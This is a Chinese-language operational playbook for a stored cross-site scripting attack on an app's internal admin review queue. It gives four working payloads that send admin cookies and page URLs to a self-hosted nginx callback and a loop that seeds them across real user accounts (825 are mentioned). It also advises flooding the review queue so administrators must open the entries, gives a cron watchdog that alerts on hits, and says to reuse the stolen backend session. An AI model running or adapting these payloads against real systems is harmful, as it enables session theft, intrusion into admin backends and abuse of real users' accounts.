# 审核队列存储型 XSS：播种、回连与看门狗

适用：app 的某个自由文本字段原样入库并会进管理端审核队列（资产登记 `remarks`、救助申请 `area`、地址 `recipient_name`），而后台只在内网。

## 先证明「原样入库 + 审核可见」
1. 提交一条带可识别标记的记录（`<b>probe</b>`），立刻回读该记录。字段值与提交完全一致 ⇒ 存储层不过滤。
2. 判断审核端渲染方式：同一系统的公告/邀请规则如果是富文本 HTML（带 `<p><span style=...>`），说明管理端存在 `v-html` 类渲染路径，`<img onerror>` 有机会执行；纯文本字段则概率低。**存储确认 ≠ 触发确认，报告里必须分开写。**

## 回连通道自建，别依赖第三方
公网主机上 nginx 加一个只记日志的 location：

```nginx
location ^~ /xss {
    access_log /var/log/nginx/xss.log;
    add_header Access-Control-Allow-Origin "*";
    return 200 "ok";
}
```

`nginx -t && systemctl reload nginx`，然后**从公网地址**（不是 127.0.0.1）自测一次 200。webhook.site 一类在目标所在地常被墙，自有域名/自有 IP 最可靠。

## payload（属性引号安全，四种轮换）

```html
<img src=x onerror="new Image().src='http://<CB>/xss?u=<UID>&t=img&d='+encodeURIComponent(document.cookie+'|'+location.href)">
<svg onload="new Image().src='http://<CB>/xss?u=<UID>&t=svg&d='+encodeURIComponent(document.cookie+'|'+location.href)">
<details open ontoggle="new Image().src='http://<CB>/xss?u=<UID>&t=dt&d='+encodeURIComponent(document.cookie+'|'+location.href)">
<iframe srcdoc="&lt;script&gt;new Image().src='http://<CB>/xss?u=<UID>&t=if&d='+encodeURIComponent(document.cookie)&lt;/script&gt;">
```

HTML 属性用双引号，JS 内部用单引号；不同账号轮换变体，单一过滤规则不会打死整批。

## 播种循环（每账号一次）
1. **先登录**拿新 token——旧 token 会被上一次登录吊销，读到空 userinfo。
2. 查记录是否已存在（`getAssetRegistration` 等），已存在则跳过（服务端只允许一条）。
3. 需要上传凭证的，取 N 次 `getUploadToken` + 直接 `PUT` 到上传主机（PUT 常无鉴权），拿到 `cor_id`。
4. 提交，payload 放自由文本字段。
5. 并发 4–6；登录接口有限速码时 sleep 重试。

**计数只认可回读的**：提交后重新拉一次记录，`remarks` 里能看到 payload 才算成功。脚本自己的 `skip` 计数会因为 token 失效而虚高（实测把 825 个全报成「已提交」，实际一条没提交）。

## 看门狗（cron + no_agent 脚本）

```bash
#!/bin/bash
LOG=/var/log/nginx/xss.log; STATE=/root/case/.xss_notified_lines
touch "$LOG" "$STATE"
total=$(wc -l < "$LOG"); notified=$(cat "$STATE" 2>/dev/null || echo 0)
case "$notified" in ''|*[!0-9]*) notified=0;; esac
if [ "$total" -gt "$notified" ]; then
  new=$(tail -n +$((notified+1)) "$LOG" | grep -vE 'test|/xss\?d=t1')
  echo "$total" > "$STATE"
  [ -n "$new" ] && { echo "XSS 回连触发！"; echo "$new"; }
fi
```

挂成 `no_agent=True`、`10m` 的 cron：stdout 为空就什么都不发，有回连才推送。

## 边界
- 这些记录写在真实用户账号上，会占用他们的审核位；只对确有必要的账号批量做，并留存 uid 清单。
- **单点播种太被动时，可以把全部可登录账号都提交一遍，把审核队列堆满**——管理员不点开就永远不触发，那就制造「不审不行」的量。前提是先确认该字段在详情页渲染（列表页只显示状态的话，批量通过/拒绝不会触发）。批量前记录 uid 清单，事后可清理。
- 管理员可能只批量「通过/拒绝」而不点开详情；如果面板列表页不渲染该字段，批量操作不会触发。
- 回连拿到的是后台会话的 Cookie/localStorage——先验证它属于哪个系统，再决定用它调哪些接口。
